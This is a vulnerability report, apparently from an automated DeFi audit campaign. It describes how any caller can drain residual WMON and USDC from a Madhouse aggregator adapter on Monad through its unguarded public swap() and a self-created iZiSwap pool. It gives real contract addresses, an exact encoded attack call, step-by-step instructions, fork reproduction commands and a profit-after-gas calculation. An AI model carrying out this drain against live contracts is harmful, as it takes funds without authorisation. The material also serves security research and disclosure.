# Madhouse — unprivileged drain of adapter residual balances via public `swap()` and permissionless iZiSwap pool creation

- **Protocol:** Madhouse (DEX Aggregator, Monad mainnet, chain id 143)
- **Campaign / wave / agent:** remaining-defi-categories, wave 31, agent 18
- **Verdict:** EXTRACTABLE (confidence: HIGH; realized on an exact-block Monad fork)
- **Primary target contract (permissionless drain surface):** Adapter proxy `0x478152a1F8cD3FDd75309CC642376ef9655d50b1` (implementation `0x54f44E229A8D6fD2375f8bC3F59ACC5A54a1D1D3`)
- **Router (parent protocol):** `0x6017684Bea9Cb6e9874fC6DBA4438271eBF9F5DA` (implementation `0x014f86136155368Ed95a2Bae97468Fbf1DC2a1aB`, UUPS/ERC1967)
- **Pinned fork state:** Monad block **134550422**, block hash `0xb3ca471d00b87d0de61ff3696c014b10b8920362bf22b8904d56dfce4e308b77`, timestamp `1798406313`; gas price `102 gwei` (base fee `100 gwei`)
- **PoC harness:** `research/campaigns/remaining-defi-categories/waves/wave_31/work/madhouse/fuzz/test/Drain.t.sol`
- **PoC log:** `research/campaigns/remaining-defi-categories/waves/wave_31/work/madhouse/evidence/drain_poc.log`
- **Address set:** `research/campaigns/remaining-defi-categories/addresses/madhouse.json`

## Summary

Madhouse is a Monad DEX aggregator whose router (`0x6017…`) forwards token swaps to a
whitelist of 20 active adapter proxies. Every adapter exposes the same public function

```solidity
swap(address tokenIn, uint256 amountIn, address tokenOut, uint256 minAmountOut, bytes calldata data, address recipient)
```

(selector `0x5566c1d9`). The adapter uses **its own token balance** as the swap input and sends
the output to the caller-supplied `recipient`. There is **no `msg.sender == router` gate** and no
check that `amountIn` was transferred in by the caller. The router normally pre-transfers tokens to
the adapter before calling it, but because the function is unrestricted, any external account can
call it directly and spend any token balance sitting in the adapter.

The adapter `0x4781…` currently holds residual funds:

- `21.547543000494351433 WMON` (`21547543000494351433` wei)
- `0.658284 USDC` (`658284` base units)
- plus various airdropped/dust tokens (not required for the exploit)

The adapter's swap routes to iZiSwap's `Swap` contract (`0x34bc1b87f60e0a30c0e24FD7Abada70436c71406`).
A direct call with `data = 0x002710` (fee tier 10000) spends adapter funds, but the existing
WMON/USDC iZiSwap pool has almost no usable liquidity. Since iZiSwap's factory (`0x8c7d3063579bBdB0b90997e18A770eaE32E1eBb08`)
and LiquidityManager (`0x19b683A2F45012318d9B2aE1280d68d3eC54D663`) are permissionless, an attacker
creates their own token `T` (address > WMON/USDC), creates a pool, mints a wide-range LP position,
then calls the adapter's public `swap()` so the adapter's tokens enter the attacker's pool; the
attacker then removes their liquidity and collects the adapter's tokens. No privilege, signature,
or victim interaction is required. The iZiSwap pool tokens and LP NFT are controlled entirely by
the attacker.

## Bug / root cause (class AGG-01 / U-03)

`MadhouseAdapter.swap(tokenIn, amountIn, tokenOut, minOut, data, recipient)` assumes its caller is
the Madhouse router and assumes `amountIn` tokens have already been transferred to the adapter.
Neither assumption is enforced on-chain:

- There is no caller allowlist / `msg.sender == router` check.
- The adapter does not `transferFrom(msg.sender, address(this), amountIn)`; it approves the DEX and
  swaps its **existing balance** (`tokenIn.balanceOf(address(this))` effectively; passing
  `amountIn = balanceOf(adapter)` spends the adapter's balance).
- Output is sent to attacker-chosen `recipient`.

This lets any unprivileged EOA/contract drain residual balances held by adapters. Of the 23
adapter proxies, `0x4781…` is the only one holding significant WMON/USDC at the pin (other
adapters hold spam/dust tokens; see `addresses/madhouse.json`). The router itself also holds
only airdropped dust and has no unprivileged sweep.

## Attack path

1. Deploy a minimal ERC-20 `T` whose address is greater than `WMON` (and a second `T2` greater than
   `USDC`; in the PoC a CREATE loop produces a suitable address), and mint infinite supply to
   self.
2. Call `iZiSwap LiquidityManager.createPool(tokenX=WMON, tokenY=T, fee=10000, initialPoint=0)`
   and `mint(MintParam{lid..., pl=-40000, pr=40000, xLim=5e18, yLim=1e30})`; seed 5 WMON and a
   large amount of worthless `T` (same pattern for USDC/T2 with 0.1–2 USDC).
3. Call the deployed adapter directly:
   `adapter.call(abi.encodeWithSelector(0x5566c1d9, WMON, adapterWMONBalance, address(T), 0, hex"002710", address(this)))`.
   The adapter approves iZiSwap and swaps its whole WMON balance into the attacker's pool; `T` is
   sent to the attacker.
4. Call `LiquidityManager.decLiquidity(lid, liquidity, 0, 0, block.timestamp)` then
   `collect(address(this), lid, type(uint128).max, type(uint128).max)`. The LP position now
   contains the attacker's seeded WMON **plus the adapter's WMON**. Repeat with the `USDC/T2`
   pool for the adapter's USDC.
5. Attacker repays any capital (none borrowed) and keeps the adapter's funds minus iZiSwap fees
   and Monad gas.

## Before / after state (PoC on exact block 134550422)

WMON test (`test_drain_adapter_wmon`):

| State | Adapter WMON | Attacker WMON | Attacker net vs capital |
|---|---:|---:|---:|
| Before | `21,547,543,000,494,351,433` wei | `5,000,000,000,000,000,000` wei initial capital | 0 |
| After adapter swap | `3` wei | — | — |
| After LP withdrawal | — | `26,439,805,285,491,879,670` wei | **`21,439,805,285,491,879,670` wei = 21.43980528549187967 WMON** |

USDC test (`test_drain_adapter_usdc`):

| State | Adapter USDC | Attacker USDC | Attacker net vs capital |
|---|---:|---:|---:|
| Before | `658,284` units | `2,000,000` units initial capital | 0 |
| After adapter swap | `0` units | — | — |
| After LP withdrawal | — | `2,654,989` units | **`654,989` units = 0.654989 USDC** |

The small shortfall between adapter loss and attacker gain is the iZiSwap pool/protocol fee
(1% fee tier; ~0.0033 USDC and ~0.1077 WMON).

PoC transaction gas (Foundry, including mock-token deployment, pool creation, mint, adapter call,
decLiquidity and collect): `7,040,646` gas (WMON) + `7,819,471` gas (USDC) = `14,860,117` gas.
At the pinned gas price of 102 gwei: `14,860,117 × 102 gwei = 1.5157 MON`.

## Economics

DefiLlama coin prices at audit time:

- WMON = `$0.009096604660103662`
- USDC = `$0.99977457375`

Extraction value:

- `21.43980528549187967 WMON × $0.00909660466 = $0.19502943`
- `0.654989 USDC × $0.99977457 = $0.65484135`
- Gross: **`$0.84987078`**

Gas:

- Conservative gas at pinned 102 gwei: `1.515731934 MON × $0.00909660466 = $0.01378801`
- Net after gas: **`≈ $0.83608277` positive**

Capital lockup: 5 WMON (seed) + 2 USDC (seed), all recovered in the same transaction; no flash
loan / capital cost is required. Even draining only the USDC leg alone yields ≈`$0.648` net after
gas. This clears the campaign's "net positive after gas" economics test.

## Reproduction

```bash
cd [local-workspace]
set -a; . ./.env; set +a
cd research/campaigns/remaining-defi-categories/waves/wave_31/work/madhouse/fuzz
RPC="https://lb.drpc.org/ogrpc?network=monad&dkey=$DRPC_API_KEY"
forge test --match-contract DrainTest -vv --rpc-url "$RPC" --fork-block-number 134550422
```

Expected: both tests PASS, `adapter swap ok true`, adapter balances reduced to 3 wei WMON / 0
USDC, and net profits printed above. The test uses `vm.prank(V2PAIR)` only to source 2 USDC of
test capital from an unrelated Uniswap V2 pair; in a real attack the attacker supplies their own
2 USDC capital. The adapter, router, iZiSwap factory/LiquidityManager/swap contracts are the real
deployed bytecode at the pinned block; no model contracts are used for the target.

## Risks / caveats

- The underlying attestation is **protocol-contract residual custody**, not user wallet theft:
  anyone can call all adapters; only adapters holding value are profitable. At pin, the valuable
  balance is on adapter `0x4781…` (~$0.85); other adapters hold only spam/dust tokens.
- The adapter stays live and owner-controlled; the owner can rescue residual balances with
  `rescueTokens`/`rescueNative` (selector `0x5431c94e` on adapters, owner only). The owner has not
  done so. If the owner rescues funds before exploitation, the path disappears.
- The exploit needs iZiSwap pool creation/mint/withdraw in the same transaction; both contracts
  are public and were live at the pin. If iZiSwap were paused/removed, the existing pool lacks
  liquidity; however no pause was observed in the tested calls.
- The extractable amount is small in USD terms (~$0.84 net), but it is strictly unprivileged,
  net-positive after gas, and repeatable per adapter balance.

## Files

- `addresses/madhouse.json` (48-creation deployment map + lineage)
- `waves/wave_31/work/madhouse/fuzz/test/Drain.t.sol`
- `waves/wave_31/work/madhouse/evidence/drain_poc.log`
- `waves/wave_31/work/madhouse/evidence/final_state.json`
- `waves/wave_31/results/madhouse.json`
